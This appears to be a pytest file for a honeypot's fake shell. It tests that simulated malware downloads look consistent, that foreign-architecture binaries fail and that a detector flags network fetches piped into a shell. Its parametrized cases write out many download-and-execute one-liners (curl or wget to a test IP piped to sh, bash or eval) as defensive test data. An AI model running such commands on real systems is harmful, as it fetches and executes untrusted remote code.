"""A file that was never really fetched agrees with itself (honeypot/core/unfetched.py)."""

import re

import pytest

from honeypot.core import dropper, unfetched
from honeypot.core.shell_parser import parse
from honeypot.core.session import session_manager
from honeypot.tests.test_scheduled_jobs import _active, _run  # noqa: F401 - fixture

AT = "http://198.51.100.7"


async def test_every_program_tells_the_same_size(session):
    said = await _run(session, f"cd /tmp; wget -q {AT}/bot.x86_64 -O b; stat -c %s b; wc -c < b; cat b | wc -c; ls -l b | awk '{{print $5}}'; "
                               "cp b c; stat -c %s c; dd if=b 2>/dev/null | wc -c")
    assert len(set(said.split())) == 1 and int(said.split()[0]) > 1000


async def test_the_size_is_the_one_the_download_announced(session):
    said = await _run(session, f"cd /tmp; wget {AT}/bot.x86_64 2>&1 | grep Length; stat -c %s bot.x86_64")
    announced, kept = re.search(r"Length: (\d+)", said)[1], said.split()[-1]
    assert announced == kept


async def test_sums_hold_and_differ(session):
    said = await _run(session, f"cd /tmp; wget -q {AT}/a.x86 {AT}/b.x86; md5sum a.x86; md5sum < a.x86; cp a.x86 c; md5sum c; md5sum b.x86")
    first, again, copied, other = [row.split()[0] for row in said.splitlines()]
    assert first == again == copied != other


@pytest.mark.parametrize("name, described, status", [
    ("bot.x86_64", "x86-64", 0), ("bot.arm7", "ARM", 126), ("bot.mips", "MIPS", 126), ("mirai.sh4", "Renesas SH", 126),
])
async def test_a_program_for_another_processor_does_not_run(session, name, described, status):
    said = await _run(session, f"cd /tmp; wget -q {AT}/{name} -O x; chmod +x x; file x; ./x; echo $?")
    assert "ELF" in said and described in said
    assert said.endswith(f"{status}\n") and ("Exec format error" in said) == bool(status)


@pytest.mark.parametrize("name, line", [
    ("kit.tar.gz", "gzip -t kit.tar.gz && tar tzf kit.tar.gz | wc -l"),
    ("kit.tgz", "tar xzf kit.tgz && ls | wc -l"),
    ("kit.zip", "unzip -l kit.zip | wc -l"),
    ("list.gz", "gunzip -c list.gz | wc -c"),
])
async def test_an_archive_opens(session, name, line):
    said = await _run(session, f"mkdir /tmp/k; cd /tmp/k; wget -q {AT}/{name}; {line}; echo $?")
    assert said.endswith("0\n") and int(said.split()[0]) > 0


async def test_nothing_made_up_is_recorded_as_an_upload(session):
    await _run(session, f"cd /tmp; wget -q {AT}/bot.x86; cp bot.x86 y; curl -s {AT}/z > z; tar czf k.tgz bot.x86")
    from honeypot.capture import shell_capture
    from honeypot.core.shell_state import shell_states

    await shell_capture.flush_session_files(session, shell_states.peek(session))
    record = await session_manager.get_session(session)
    assert [u.get("remote_path") for u in record.files_uploaded] == []


def test_the_content_is_the_same_every_time():
    for name in ("a.x86_64", "a.arm", "a.sh", "a", "a.py", "a.tar.gz"):
        body = unfetched.content(7, f"{AT}/{name}")
        assert body == unfetched.content(7, f"{AT}/{name}") != unfetched.content(8, f"{AT}/{name}")
        assert len(body) == unfetched.size(7, f"{AT}/{name}")


@pytest.mark.parametrize("line, runs", [
    ("x | sh", True), ("x | bash -", True), ("x | sudo -E bash -", True), ("x | sudo -u root bash -s -- a", True), ("x | env A=1 sh", True),
    ("x | timeout -k 5 9 /bin/bash", True), ("x | busybox sh", True), ("x | (cat | sh)", True), ("x | nohup sh", True), ("x | python3 -", True),
    ("x | bash -x", True), ("x | bash /dev/stdin a", True), ("x | nice -n 5 bash", True),
    ("x | sh setup.sh", False), ("x | grep sh", False), ("x | bash -c 'cat'", False), ("x | python3 -c 'import sys'", False),
    ("x | tee sh", False), ("x | sudo tee /etc/x", False), ("x | cat", False), ("x | python3 -m json.tool", False),
])
def test_what_runs_its_input(line, runs):
    assert dropper.runs_input(parse(line).statements[0][1][-1]) is runs


@pytest.mark.parametrize("line, piped", [
    ("(curl -s {0}||wget -qO- {0})|sh", True), ("bash <(curl -s {0})", True), (". <(wget -qO- {0})", True), ('bash -c "$(curl -fsSL {0})"', True),
    ('eval "$(wget -qO- {0})"', True), ("bash < <(curl -s {0})", True), ("$(curl -s {0})", True), ("curl -s {0} | base64 -d | sudo bash", True),
    ("wget -qO- {0} > /tmp/x | sh", False), ("curl -s {0} | sh -c 'cat > /tmp/x'", False), ("echo $(curl -s {0}) | cat", False),
    ("curl -s {0} -o /tmp/x; sh /tmp/x", False), ("echo id | sh; curl -s {0}", False), ("x=$(curl -s {0}); echo $x | cat", False),
])
async def test_a_fetch_handed_to_a_shell_is_marked(session, line, piped):
    await _run(session, line.format(f"{AT}/a"))
    record = await session_manager.get_session(session)
    marks = {e["piped_to_shell"] for e in record.network_events if e.get("event_type") == "file_download"}
    assert marks == {piped}
